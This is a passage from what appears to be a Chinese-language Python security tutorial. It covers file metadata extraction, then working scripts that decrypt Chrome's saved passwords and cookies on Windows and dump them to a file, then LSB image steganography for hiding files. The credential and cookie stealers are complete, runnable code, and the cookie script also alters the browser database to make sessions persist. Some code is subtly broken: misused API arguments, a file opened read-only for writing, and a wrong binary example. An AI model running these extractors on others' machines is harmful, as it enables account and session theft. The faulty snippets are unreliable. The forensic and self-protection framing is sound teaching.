注意`/ModDate`和`/CreationDate`分别是最后修改日期和创建日期，采用PDF日期时间格式。如果你想将此格式转换为Python的datetime格式，可以查看[这个StackOverflow答案](https://stackoverflow.com/questions/12309298)。

#### 提取图像元数据

在本节中，你将学习如何使用Pillow库提取图像中的有用元数据。
诸如数码相机、智能手机和扫描仪等设备使用[EXIF标准](https://en.wikipedia.org/wiki/Exif)来保存图像或音频文件。此标准包含许多可提取的有价值标签，这对于取证调查可能很有帮助，例如设备的制造商和型号、图像创建的确切日期和时间，甚至某些设备上的GPS信息。
请注意，存在用于提取元数据的免费工具，例如Linux上的ImageMagick或ExifTool。同样，这段代码的目标是用Python提取元数据。
要开始，你需要安装Pillow库：

```
$ pip install Pillow
```

打开一个新的Python文件并跟随操作：

```
from PIL import Image
from PIL.ExifTags import TAGS
```

现在这只能在JPEG图像文件上工作，拿任何你拍摄的图像并用此代码测试（如果你想尝试我的图像，可以在[此链接](https://github.com/PacktPublishing/Hands-On-Forensics-with-Python/blob/master/Chapter03/images/IMG_20190325_165038.jpg)找到它）：
让我们创建整个函数，负责提取图像元数据：

```
def get_image_metadata(image_file):
```## 提取视频元数据

在你的 Python 应用程序中包含视频或任何媒体文件的元数据有许多原因。视频元数据是关于视频文件的所有可用信息，例如专辑、曲目、标题和作曲者，或者是技术元数据，例如宽度、高度、编解码器类型、帧率、时长等等。

在本节中，我们将创建另一个函数，使用 FFmpeg 和 tinytag 库从视频和音频文件中提取元数据。让我们安装它们：

```
$ pip install ffmpeg-python tinytag
```

FFmpeg 有许多 Python 封装库。然而，`ffmpeg-python` 对于简单和复杂的用法都表现良好。以下是负责提取元数据的函数：

```python
def get_media_metadata(media_file):
    # 使用 ffprobe 命令从媒体文件中提取所有可能的元数据
    ffmpeg_data = ffmpeg.probe(media_file)["streams"]
    tt_data = TinyTag.get(media_file).as_dict()
    # 将两个数据添加到一个字典中
    return {**tt_data, **ffmpeg_data}
```

`ffmpeg.probe()` 方法在底层使用 `ffprobe` 命令来提取技术元数据，例如时长、宽度、声道等等。

`TinyTag.get()` 返回一个包含音乐/视频元数据的对象，如专辑、曲目、作曲者等。

现在，我们有了用于 PDF 文档、图像和视频/音频的三个函数。让我们编写代码，根据传入文件的扩展名来处理调用哪个函数：

```python
if __name__ == "__main__":
    file = sys.argv[1]
    if file.endswith(".pdf"):
        pprint(get_pdf_metadata(file))
    elif file.endswith(".jpg"):
        pprint(get_image_metadata(file))
    else:
        pprint(get_media_metadata(file))
```

如果通过命令行参数传递的文件扩展名以 `.pdf` 结尾，那它肯定是 PDF 文档。对于 JPEG 文件也是如此。

在 `else` 语句中，我们调用 `get_media_metadata()` 函数，因为它支持多种扩展名，例如 MP3、MP4 和许多其他媒体扩展名。

### 运行代码

首先，让我们用一个 PDF 文档试试：

```
$ python metadata.py bert-paper.pdf
{'/Title': pikepdf.String(''), '/ModDate': pikepdf.String('D:20190528000751Z'), '/Keywords': pikepdf.String(''), '/PTEX.Fullbanner': pikepdf.String('This is pdfTeX, Version 3.14159265-2.6-1.40.17 (TeX Live 2016) kpathsea version 6.2.2'), '/Producer': pikepdf.String('pdfTeX-1.40.17'), '/CreationDate': pikepdf.String('D:20190528000751Z'), '/Creator': pikepdf.String('LaTeX with hyperref package'), '/Trapped': pikepdf.Name('/False'), '/Author': pikepdf.String(''), '/Subject': pikepdf.String('')}
```

每个文档都有其元数据，有些包含的比其他的更多。

现在让我们用一个音频文件试试：

```
$ python metadata.py Eurielle_Carry_Me.mp3
{ 'album' : 'Carry Me' ,
'albumartist' : 'Eurielle' ,
'artist' : 'Eurielle' ,
'audio_offset' : 4267 ,
'avg_frame_rate' : 'o/o' ,
'bit_rate' : '128000' ,
'bitrate' : 128.0 ,
'bits_per_sample' : 0 ,
'channel_layout' : 'stereo' ,
'channels' : 2 ,
'codec_long_name' : 'MP3 (MPEG audio layer 3)' ,
'codec_name' : 'mp3' ,
'codec_tag' : '0x0000' ,
'codec_tag_string' : '[0][0][0][0]' ,
'codec_time_base' : '1/44100' ,
'codec_type' : 'audio' ,
'comment' : None ,
'composer' : None ,
'disc' : '1' ,
'disc_total' : None ,
'disposition' : { 'attached_pic' : 0 ,
'clean_effects' : 0 ,
'comment' : 0 ,
'default' : 0 ,
'dub' : 0 ,
'forced' : 0 ,
'hearing_impaired' : 0 ,
'karaoke' : 0 ,
'lyrics' : 0 ,
'original' : 0 ,
'timed_thumbnails' : 0 ,
'visual_impaired' : 0 },
'duration' : '277.838367' ,
'duration_ts' : 3920855040 ,
'extra' : {},
'filesize' : 4445830 ,
'genre' : None ,
'index' : 0 ,
'r_frame_rate' : '0/0' ,
'sample_fmt' : 'fltp' ,
'sample_rate' : '44100' ,
'samplerate' : 44100 ,
'side_data_list' : [{ 'side_data_type' : 'Replay Gain' }],
'start_pts' : 353600 ,
'start_time' : '0.025057' ,
'tags' : { 'encoder' : 'LAME3.99r' },
'time_base' : '1/14112000' ,
'title' : 'Carry Me' ,
'track' : '1' ,
'track_total' : None ,
'year' : '2014' }
```

太棒了！以下是对一张我用手机拍摄的图片的执行结果：

```
$ python metadata.py image.jpg
{'DateTime': '2016:11:10 19:33:22',
'ExifOffset': 226,
'Filename': 'image.jpg',
'Frames in Image': 1,
'Image Format': 'JPEG',
'Image Height': 2988,
'Image Mode': 'RGB',
'Image Size': (5312, 2988),
'Image Width': 5312,
'Image is Animated': False,
'ImageLength': 2988,
'ImageWidth': 5312,
'Make': 'samsung',
'Model': 'SM-G920F',
'Orientation': 1,
'ResolutionUnit': 2,
'Software': 'G920FXXS4DPI4',
'XResolution': 72.0,
'YCbCrPositioning': 1,
'YResolution': 72.0}
```

一堆有用的信息。通过快速搜索 `Model`，我得出结论，这张图片是由三星 Galaxy S6 拍摄的。在其他设备拍摄的图片上运行此程序，你会看到不同的（可能更多的）字段。

你可以随时通过 [此链接](https://example.org) 或 [这个 GitHub 仓库](https://example.org) 访问整本书的文件。

### 从 Chrome 中提取密码

在取证中，从最流行的浏览器中提取保存的密码是一项便捷的任务，因为 Chrome 会将密码保存在本地的 SQLite 数据库中。然而，手动操作可能非常耗时。

由于 Chrome 将你的大量浏览数据本地保存在你的磁盘上，在本书的这一部分，我们将编写 Python 代码来提取 Windows 机器上 Chrome 中保存的密码；我们还将制作一个快速脚本以保护自己免受此类攻击。

```
$ pip install pycryptodome pypiwin32
```

打开一个名为 `chromepass.py` 的新 Python 文件，并导入必要的模块：

```python
import os
import json, base64, sqlite3, win32crypt, shutil, sys
from Crypto.Cipher import AES
from datetime import datetime, timedelta
```

在直接提取 Chrome 密码之前，我们需要定义一些有用的函数，这些函数将在主函数中为我们提供帮助：

```python
def get_chrome_datetime(chromedate):
    """从 Chrome 格式的日期时间返回一个 `datetime.datetime` 对象。
    由于 `chromedate` 格式是自 1601 年 1 月以来的微秒数"""
    return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
    local_state = json.loads(local_state)
    # 从 Base64 解码加密密钥

## key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])

# 移除 DPAPI 字符串
key = key[5:]

# 返回最初使用从当前用户登录凭证派生的会话密钥加密的已解密密钥
# 文档: http://timgolden.me.uk/pywin32-docs/win32crypt.html
return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
```

```
def decrypt_password(password, key):
    try:
        # 获取初始化向量
        iv = password[3:15]
        password = password[15:]

        # 生成密码器
        cipher = AES.new(key, AES.MODE_GCM, iv)

        # 解密密码
        return cipher.decrypt(password)[:-16].decode()

    except:
        try:
            return str(win32crypt.CryptUnprotectData(password, None, None, None, 0)[1])
        except:
            # 不支持
            return ""
```

`get_chrome_datetime()` 函数负责将 Chrome 日期格式转换为人类可读的日期时间格式。

`get_encryption_key()` 函数提取并解码用于加密密码的 AES 密钥。它存储在路径 `%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Local State` 的 JSON 文件中。

`decrypt_password()` 接受加密密码和 AES 密钥作为参数，并返回解密后的密码版本。

### 主函数

下面是主函数：

```python
def main(output_file):
    # 获取 AES 密钥
    key = get_encryption_key()

    # 本地 sqlite Chrome 数据库路径
    db_path = os.path.join(os.environ["USERPROFILE"],
                           "AppData", "Local",
                           "Google", "Chrome", "User Data", "default", "Login Data")

    # 将文件复制到另一个位置
    # 因为如果 Chrome 当前正在运行，数据库将被锁定
    filename = "ChromeData.db"
    shutil.copyfile(db_path, filename)

    # 连接到数据库
    db = sqlite3.connect(filename)
    cursor = db.cursor()

    # `logins` 表包含我们需要的数据
    cursor.execute("select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created")

    # 遍历所有行
    for row in cursor.fetchall():
        origin_url = row[0]
        action_url = row[1]
        username = row[2]
        password = decrypt_password(row[3], key)
        date_created = row[4]
        date_last_used = row[5]

        if username or password:
            with open(output_file, "a") as f:
                print(f"Origin URL: {origin_url}", file=f)
                print(f"Action URL: {action_url}", file=f)
                print(f"Username: {username}", file=f)
                print(f"Password: {password}", file=f)

                if date_created != 8640000000 and date_created:
                    print(f"Creation date: {str(get_chrome_datetime(date_created))}", file=f)

                if date_last_used != 8640000000 and date_last_used:
                    print(f"Last Used: {str(get_chrome_datetime(date_last_used))}", file=f)

                print("=" * 50, file=f)
        else:
            continue

    cursor.close()
    db.close()

    try:
        # 尝试删除复制的 db 文件
        os.remove(filename)
    except:
        pass
```

首先，我们使用先前定义的 `get_encryption_key()` 函数获取加密密钥。之后，我们将包含已保存密码的 SQLite 数据库（位于 `%USERPROFILE%\AppData\Local\Google\Chrome\User Data\default\Login Data`）复制到当前目录并连接它；这是因为当 Chrome 当前正在运行时，原始数据库文件将被锁定。接着，我们对 `logins` 表执行选择查询，并遍历所有登录行；我们还解密每个密码，并将 `date_created` 和 `date_last_used` 日期时间重新格式化为更人类可读的格式。

最后，我们将凭证写入文件并从当前目录中删除数据库副本。

让我们调用主函数并传递输出文件：

```python
if __name__ == "__main__":
    output_file = sys.argv[1]
    main(output_file)
```

很好，我们完成了。让我们运行它：

```
$ python chromepass.py credentials.txt
```

输出文件应包含类似下面的文本（显然，我分享的是虚假凭证）：

```
Origin URL: https://accounts.google.com/SignUp
Action URL: https://accounts.google.com/SignUp
Username: email@gmail.com
Password: rU91aQktOuqVzeq
Creation date: 2022-05-25 07:50:41.416711
Last Used: 2022-05-25 07:50:41.416711
========================================
Origin URL: https://cutt.ly/register
Action URL: https://cutt.ly/register
Username: email@example.com
Password: AfE9P205f5U
Creation date: 2022-07-13 08:31:25.142499
Last Used: 2022-07-13 09:46:24.375584
========================================
```

这些是我们 Chrome 浏览器上保存的密码！现在你知道了，你机器上有许多敏感信息，很容易被这样的脚本读取。

### 保护自己

正如你所看到的，将 Chrome 上保存的密码留在电脑上是相当危险的。任何人都可以提取你在 Chrome 上保存的所有密码。我们如何保护自己免受此类恶意脚本的侵害？最简单的方法之一是编写一个脚本访问该数据库，并从 `logins` 表中删除所有行：

```python
import sqlite3, os

db_path = os.path.join(os.environ["USERPROFILE"],
                       "AppData", "Local",
                       "Google", "Chrome", "User Data", "default", "Login Data")
db = sqlite3.connect(db_path)
cursor = db.cursor()

# `logins` 表包含我们需要的数据
cursor.execute("select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created")
n_logins = len(cursor.fetchall())
print(f"Deleting a total of {n_logins} logins...")

cursor.execute("delete from logins")
cursor.connection.commit()
```

你需要关闭 Chrome 浏览器，然后运行该脚本。以下是我的输出：

```
Deleting a total of 204 logins...
```

当你再次打开 Chrome 时，你会注意到登录表单的自动填充功能不再存在。运行第一个脚本，你会发现它没有任何输出，所以我们已经成功地保护了自己！

所以，作为一个建议，你首先运行密码提取器查看机器上保存的密码，然后为了保护自己，你运行上面的代码来删除它们。注意，本节只讨论了包含登录凭证的 Login Data 文件。我邀请你进一步探索同一目录。例如，有 History 文件，包含所有访问过的 URL 和关键词搜索，以及一堆其他元数据。还有 Cookies、Media History、Preferences、QuotaManager、Reporting and NEL、Shortcuts、Top Sites 和 Web Data。这些都是你可以访问的 SQLite 数据库。确保你复制数据库然后打开它，这样你就不用在想访问时关闭 Chrome。在下一节中，我们将使用 Cookies 文件提取你 Chrome 浏览器中所有可用的 cookies。

### 从 Chrome 提取 Cookies

本节将教你如何提取 Chrome cookies 并在你的 Windows 机器上使用 Python 解密它们。

首先，所需的库与 Chrome 密码提取器相同。如果还没有安装，请安装它们：

```
$ pip install pycryptodome pypiwin32
```

打开一个名为 `chrome_cookie.py` 的新 Python 文件，并导入必要的模块：

```python
import os, json, base64, sqlite3, shutil, win32crypt, sys
from datetime import datetime, timedelta
import win32crypt # pip install pypiwin32
from Crypto.Cipher import AES # pip install pycryptodome
```

下面是我们之前在密码提取器部分看到的两个便捷函数；它们将在后面帮助我们提取 cookies：

```python
def get_chrome_datetime(chromedate):
    """Return a `datetime.datetime` object from a chrome format datetime
    Since `chromedate` is formatted as the number of microseconds since January, 1601"""
    if chromedate != 86400000000 and chromedate:
        try:
            return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)
        except Exception as e:
            print(f"Error: {e}, chromedate: {chromedate}")
            return chromedate
    else:
        return ""

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
``````python
with open(local_state_path, "r", encoding="utf-8") as f:
    local_state = f.read()
    local_state = json.loads(local_state)

    # 从 Base64 解码加密密钥
    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])

    # 移除 'DPAPI' 字符串
    key = key[5:]

    # 返回最初使用从当前用户登录凭据派生的会话密钥加密的已解密密钥
    # 文档：http://timgolden.me.uk/pywin32-docs/win32crypt.html
    return win32crypt.CryptUnprotectData(key, None, None,
        None, None, 0)


def decrypt_data(data, key):
    try:
        # 获取初始化向量
        iv = data[3:15]
        data = data[15:]
        # 生成密码器
        cipher = AES.new(key, AES.MODE_GCM, iv)
        # 解密密码
        return cipher.decrypt(data)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(data, None, None, None, 0)[1])
        except:
            # 不支持
            return ""

上述函数接受数据和 AES 密钥作为参数，并使用密钥解密数据并返回。现在我们有了所需的一切，让我们深入主函数：

def main(output_file):
    # 本地 SQLite Chrome Cookie 数据库路径
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                          "Google", "Chrome", "User Data", "Default", "Network",
                          "Cookies")
    # 将文件复制到当前目录
    # 因为如果 Chrome 当前打开，数据库将被锁定
    filename = "Cookies.db"
    if not os.path.isfile(filename):
        # 当文件在当前目录中不存在时复制文件
        shutil.copyfile(db_path, filename)

包含 Cookie 数据的文件位于 db_path 变量定义的位置。我们需要将其复制到当前目录，因为当 Chrome 浏览器打开时，数据库将被锁定。

连接到 SQLite 数据库：

    # 连接到数据库
    db = sqlite3.connect(filename)
    # 忽略解码错误
    db.text_factory = lambda b: b.decode(errors="ignore")
    cursor = db.cursor()

    # 从 `cookies` 表中获取 Cookie
    cursor.execute("""
        SELECT host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value
        FROM cookies""")

    # 你也可以按域名搜索，例如 thepythoncode.com
    # cursor.execute("""
    #     SELECT host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value
    #     FROM cookies
    #     WHERE host_key like '%thepythoncode.com%'""")

连接到数据库后，我们忽略解码错误以防万一；然后我们使用 cursor.execute() 函数查询 cookies 表以获取此文件中存储的所有 Cookie。你可以按域名过滤 Cookie，如注释代码所示。
现在让我们获取 AES 密钥并遍历 cookies 表的行并解密所有加密数据：

    # 获取 AES 密钥
    key = get_encryption_key()

    for host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value in cursor.fetchall():
        if not value:
            decrypted_value = decrypt_data(encrypted_value, key)
        else:
            # 已解密
            decrypted_value = value

        with open(output_file) as f:
            print(f"""
            Host: {host_key}
            Cookie name: {name}
            Cookie value (decrypted): {decrypted_value}
            Creation datetime (UTC): {get_chrome_datetime(creation_utc)}
            Last access datetime (UTC): {get_chrome_datetime(last_access_utc)}
            Expires datetime (UTC): {get_chrome_datetime(expires_utc)}
            """, file=f)

        # 使用解密后的值更新 cookies 表
        # 并使会话 Cookie 持久化
        cursor.execute("""
            UPDATE cookies SET value = ?, has_expires = 1,
            expires_utc = 99999999999999999, is_persistent = 1, is_secure = 0
            WHERE host_key = ?
            AND name = ?""", (decrypted_value, host_key, name))

        # 提交更改
        db.commit()

    # 关闭连接
    db.close()

    try:
        # 尝试删除复制的数据库文件
        os.remove(filename)
    except:
        pass

我们使用之前定义的 decrypt_data() 函数解密 encrypted_value 列；我们打印结果并将 value 列设置为解密后的数据。我们还通过将 is_persistent 设置为 1 和 is_secure 设置为 0 来使 Cookie 持久化，以表明它不再被加密。
最后，让我们调用主函数：

if __name__ == "__main__":
    output_file = sys.argv[1]
    main(output_file)

让我们执行脚本：

```
$ python chrome_cookie.py cookies.txt
```

它将打印存储在 Chrome 浏览器中的所有 Cookie，包括加密的 Cookie。以下是写入 cookies.txt 文件的结果示例：

```
======================================================================
Host: www.example.com
Cookie name: _fakecookiename
Cookie value (decrypted): jLzlxkuEGJbygTHWAsNQRXUaieDFplZP
Creation datetime (UTC): 2021-01-16 04:52:35.794367
Last access datetime (UTC): 2021-03-21 10:05:41.312598
Expires datetime (UTC): 2022-03-21 09:55:48.758558
======================================================================
...
```

太好了，现在你知道如何提取你的 Chrome Cookie 并在 Python 中使用它们了。
为了保护自己，我们可以清除 Chrome 浏览器中的所有 Cookie，或者在原始 Cookies 文件中使用 SQL 的 DELETE 命令删除 Cookie，就像我们在密码提取器代码中所做的那样。
另一个替代解决方案是使用隐身模式。在这种情况下，Chrome 浏览器不会保存浏览历史记录、Cookie、网站数据或任何其他用户信息。
值得注意的是，如果你想直接在 Python 中使用你的 Cookie，而无需像我们这里这样提取它们，有一个很棒的库可以帮助你做到这一点。查看它[这里](here)。

## # 在图像中隐藏数据

在本书的这一部分，你将学习如何使用 Python 通过 OpenCV 和 NumPy 库将数据隐藏到图像中。这被称为隐写术。

#### 什么是隐写术？

隐写术是将文件、消息、图像或视频隐藏在另一个文件、消息、图像或视频中的实践。隐写术一词源于希腊语单词 "steganos"（意为隐藏或覆盖）和 "graphe"（意为书写）。黑客经常使用它在图像、视频或音频文件等媒体文件中隐藏秘密消息或数据。尽管隐写术有许多合法用途，例如数字水印，但恶意软件程序员也被发现使用它来混淆恶意代码的传输。

我们将编写 Python 代码，使用最低有效位来隐藏数据。

#### 什么是最低有效位？

最低有效位（LSB）是一种修改每个像素的最后一位并用数据位替换的技术。它仅适用于无损压缩图像，这意味着文件以压缩格式存储。然而，这种压缩不会导致数据丢失或修改。PNG、TIFF 和 BMP 是无损压缩图像文件格式的示例。你可能已经知道，图像由多个像素组成，每个像素包含三个值（红色、绿色和蓝色），范围从 0 到 255。换句话说，它们是 8 位值。例如，值 225 的二进制是 11100001，依此类推。为了简化过程，让我们举一个例子来说明这种技术是如何工作的；假设我想在 4x3 图像中隐藏消息 "hi"。以下是示例图像像素值：

+   [[(225, 12, 99), (155, 2, 50), (99, 51, 15), (15, 55, 22)],
[(155, 61, 87), (63, 30, 17), (1, 55, 19), (99, 81, 66)],
[(219, 77, 91), (69, 39, 50), (18, 200, 33), (25, 54, 190)]]

通过查看 [ASCII 表](the_ASCII_Table)，我们可以将 "hi" 消息转换为十进制值，然后转换为二进制：

```
0110100 0110101
```

现在，我们逐个遍历像素值；在
```将数据转换为二进制时，我们依次用消息位替换每个最低有效位。225的二进制是11100001；我们替换最后一位（高亮位），即最右侧的位（1），用第一个数据位（0）替换，得到11100000，这意味着现在的数值是224。之后，我们处理下一个值，即12，其二进制为00001100，用下一个数据位（1）替换最后一位，如此反复直到数据完全编码。

这种方式只会让像素值修改+1或-1，视觉上几乎无法察觉。我们也可以使用**2-最低有效位**，这将使像素值在-3到+3范围内变化；或使用3位，变化范围为-7到+7，依此类推。
以下是处理后的像素值（你可以自行验证）：

```
[[(224, 13, 99), (154, 3, 50), (98, 50, 15), (15, 54, 23)],
[(154, 61, 87), (63, 30, 17), (1, 55, 19), (99, 81, 66)],
[(219, 77, 91), (69, 39, 50), (18, 200, 33), (25, 54, 190)]]
```

如果你要隐藏的数据稍多，仅使用最低有效位无法完全嵌入图像时，也可以使用三个或四个最低有效位。在我们编写的代码中，会添加选项来指定使用任意数量的位。

### 开始实践

现在我们理解了将使用的技术，接下来进入Python实现。我们将使用OpenCV来操作图像；你也可以使用任何你喜欢的图像处理库（如PIL）。让我们一起安装它和NumPy：

```
$ pip install opencv-python numpy
```

打开一个新的Python文件，命名为`steganography.py`，并跟随以下步骤：

```
import cv2, os
import numpy as np
```

首先，我们实现一个函数，将任意类型的数据转换为二进制格式。在编码和解码阶段，我们将用它来将秘密数据和像素值转换为二进制：

```
def to_bin(data):
    """将`data`转换为二进制格式字符串"""
    if isinstance(data, str):
        return ''.join([format(ord(i), '08b') for i in data])
    elif isinstance(data, bytes):
        return ''.join([format(i, '08b') for i in data])
    elif isinstance(data, np.ndarray):
        return [format(i, '08b') for i in data]
    elif isinstance(data, int) or isinstance(data, np.uint8):
        return format(data, '08b')
    else:
        raise TypeError("Type not supported.")
```

### 将数据编码进图像

以下函数负责将文本数据隐藏到图像中：

```
def encode(image_name, secret_data, n_bits=2):
    # 读取图像
    image = cv2.imread(image_name)

    # 最大可编码字节数
    n_bytes = image.shape[0] * image.shape[1] * 3 * n_bits // 8

    print("[*] Maximum bytes to encode:", n_bytes)
    print("[*] Data size:", len(secret_data))

    if len(secret_data) > n_bytes:
        raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")

    print("[*] Encoding data...")

    # 添加停止条件
    if isinstance(secret_data, str):
        secret_data += "====="
    elif isinstance(secret_data, bytes):
        secret_data += b"====="

    data_index = 0

    # 将数据转换为二进制
    binary_secret_data = to_bin(secret_data)

    # 待隐藏数据的长度
    data_len = len(binary_secret_data)

    for bit in range(1, n_bits + 1):
        for row in image:
            for pixel in row:
                # 将RGB值转换为二进制格式
                r, g, b = to_bin(pixel)

                # 仅当还有数据要存储时才修改最低有效位
                if data_index < data_len:
                    if bit == 1:
                        # 红色像素的最低有效位
                        pixel[0] = int(r[:-bit] + binary_secret_data[data_index], 2)
                    elif bit > 1:
                        # 用数据位替换红色像素的第`bit`个最低有效位
                        pixel[0] = int(r[:-bit] + binary_secret_data[data_index] + r[-bit+1:], 2)
                    data_index += 1

                if data_index < data_len:
                    if bit == 1:
                        # 绿色像素的最低有效位
                        pixel[1] = int(g[:-bit] + binary_secret_data[data_index], 2)
                    elif bit > 1:
                        # 用数据位替换绿色像素的第`bit`个最低有效位
                        pixel[1] = int(g[:-bit] + binary_secret_data[data_index] + g[-bit+1:], 2)
                    data_index += 1

                if data_index < data_len:
                    if bit == 1:
                        # 蓝色像素的最低有效位
                        pixel[2] = int(b[:-bit] + binary_secret_data[data_index], 2)
                    elif bit > 1:
                        # 用数据位替换蓝色像素的第`bit`个最低有效位
                        pixel[2] = int(b[:-bit] + binary_secret_data[data_index] + b[-bit+1:], 2)
                    data_index += 1

                # 如果数据已编码完毕，则跳出循环
                if data_index >= data_len:
                    break
    return image
```

以下是`encode()`函数的功能说明：
使用OpenCV读取图像。
计算可编码数据的最大字节数。
检查是否可以将所有数据编码进图像。
添加停止条件，这将作为解码器的停止信号（当它看到此标志时就会停止解码；你当然可以实现一个更好、更高效的标志）。
最后，它修改每个像素的有效位，并用数据位替换它们。
`secret_data`可以是字符串（用于隐藏文本）或字节数组（用于隐藏任何二进制数据，如文件）。
我们将编码过程包裹在另一个遍历`n_bits`次的`for`循环中。默认的`n_bits`参数设置为2，意味着我们将在每个像素的两个最低有效位中编码数据，我们可以通过命令行参数来传递这个值。它可以低至1（能编码的数据很少），也可以高达6，但生成的图像会显得有噪点且差异明显。

### 从图像中解码数据

现在是解码器函数：

```
def decode(image_name, n_bits=1, in_bytes=False):
    print("[+] Decoding...")

    # 读取图像
    image = cv2.imread(image_name)

    binary_data = ""

    for bit in range(1, n_bits + 1):
        for row in image:
            for pixel in row:
                r, g, b = to_bin(pixel)

                binary_data += r[-bit]
                binary_data += g[-bit]
                binary_data += b[-bit]

    # 按8位分割
    all_bytes = [binary_data[i:i+8] for i in range(0, len(binary_data), 8)]

    # 从二进制位转换为字符
    if in_bytes:
        # 如果要解码的是二进制数据，
        # 我们初始化bytearray而不是字符串
        decoded_data = bytearray()
        for byte in all_bytes:
            # 从二进制转换后追加数据
            decoded_data.append(int(byte, 2))
            if decoded_data[-5:] == b"=====":
                # 如果找到停止条件，则退出循环
                break
    else:
        decoded_data = ""
        for byte in all_bytes:
            decoded_data += chr(int(byte, 2))
            if decoded_data[-5:] == "=====":
                break
    return decoded_data[:-5]
```

我们读取图像，然后读取每个图像像素的最低`n_bits`个有效位。之后，我们持续解码，直到看到我们在编码期间使用的停止条件。

我们添加了`in_bytes`布尔参数来指示数据是否为二进制数据。如果是，我们使用`bytearray()`而不是普通字符串来构建解码后的数据。
接下来，我们使用`argparse`模块解析命令行参数，并将其传递给`encode()`和`decode()`函数：

```
if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Steganography encoder/decoder, this Python scripts encode data within images.")

    parser.add_argument("-t", "--text", help="The text data to encode into the image, this only should be specified for encoding")
    parser.add_argument("-f", "--file", help="The file to hide into the image, this only should be specified while encoding")
    parser.add_argument("-e", "--encode", help="Encode the following image")
    parser.add_argument("-d", "--decode", help="Decode the following image")
```

### 运行代码

让我们运行代码。现在我有这张图片（你可以在这里获取）：

![](img/34289ac1ca48c20ab28889d99565e5a4_291_0.png)

让我们尝试将 `data.csv` 文件隐藏到其中：

```bash
$ python steganography.py -e image.PNG -f data.csv -b 1
```

我们使用 `-e` 参数传递图片，使用 `-f` 参数传递要隐藏的文件。我还指定了最低有效位数为一。不幸的是，请看输出：

```
[ * ] Maximum bytes to encode: 125028
[ * ] Data size: 370758
Traceback (most recent call last):
```

File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 135, in < module >

```python
encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
```

File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 27, in encode

```python
raise ValueError(f"[ ! ] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
```

```python
ValueError: [ ! ] Insufficient bytes (370758), need bigger image or less data.
```

这个错误是预料之中的，因为仅使用每个像素值的一个位不足以隐藏整个 363KB 的文件。因此，让我们增加位数（`-b` 参数）：

```bash
$ python steganography -e image.PNG -f data.csv -b 2
```

```
[*] Maximum bytes to encode: 250057
[*] Data size: 370758
```

```
Traceback (most recent call last):
  File "E: \repos\pythoncode -tutorials \ethical -hacking \steganography\steganograph .py", line 135 , in
    encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
  File "E: \repos\pythoncode -tutorials \ethical -hacking \steganography\steganography .py", line 27 , in encode
    raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
```

```text
ValueError: [!] Insufficient bytes ( 370758 ), need bigger image or less data.
```

两位仍然不够。最大可编码字节数是 250KB，而我们需要大约 370KB。现在增加到三位：

```bash
$ python steganography.py -e image.PNG -f data.csv -b 3
```

```
[*] Maximum bytes to encode: 375086
[*] Data size: 370758
[*] Encoding data...
[+] Saved encoded image.
```

现在你会看到 `data.csv` 已成功编码到新图片 `image_encoded.PNG` 中，并且它出现在当前目录中：

![](img/34289ac1ca48c20ab28889d99565e5a4_293_0.png)

现在让我们从 `image_encoded.PNG` 中提取数据：

```bash
$ python steganography.py -d image_encoded.PNG -f data_decoded.csv -b 3
```

```
[+] Decoding...
[+] File decoded, data_decoded.csv is saved successfully.
```

太棒了！这次我将编码后的图片传递给了 `-d` 参数。我还给 `-f` 提供了 `data_decoded.csv` 作为要写入的结果文件名。让我们重新检查我们的目录：

| 名称 | 修改日期 | 类型 | 大小 |
|---|---|---|---|
| data | 2022年6月21日 上午11:02 | CSV 文件 | 363 KB |
| data_decoded | 2022年6月28日 下午1:25 | CSV 文件 | 363 KB |
| foo | 2021年9月10日 下午4:34 | Adobe Acrobat 文档... | 83 KB |
| image | 2021年9月10日 下午4:34 | PNG 文件 | 813 KB |
| image_encoded | 2022年6月28日 下午12:42 | PNG 文件 | 644 KB |
| README | 2021年9月10日 下午4:34 | Markdown 源文件 | 2 KB |
| requirements | 2021年9月10日 下午4:34 | 文本文档 | 1 KB |
| steganography | 2022年6月27日 下午12:35 | Python 源文件 | 5 KB |
| steganography_advanced | 2022年6月28日 下午1:26 | Python 源文件 | 7 KB |

如你所见，新文件看起来与原始文件完全相同。请注意，编码和解码时必须设置相同的 `-b` 参数。

我强调，你只应在必要时（即数据量大时）增加 `-b` 参数。我曾尝试将一个更大的文件（超过 700KB）隐藏到同一张图片中，允许的最低有效位最小值是 6。以下是生成的编码图片的样子：

![](img/34289ac1ca48c20ab28889d99565e5a4_295_0.png)

所以图片显然有问题，因为像素值在 -64 到 +64 的范围内变化，这变化很大。

太棒了！你刚刚学会了如何在 Python 中自己实现隐写术！

你可能已经注意到，只有当最低有效位数（`-b` 参数）较低（例如一或二）时，生成的图片才会看起来与原始图片完全相同。因此，每当有人看到这张图片时，他们将无法检测到其中是否有隐藏数据。

如果你想隐藏的数据量很大，那么请确保使用高分辨率图片，而不是将 `-b` 参数增加到高于四，因为这会非常明显地看出图片有问题。

以下是一些你可以尝试的想法和挑战：

- 在将数据编码到图片中之前先加密数据（这在隐写术中经常使用）。
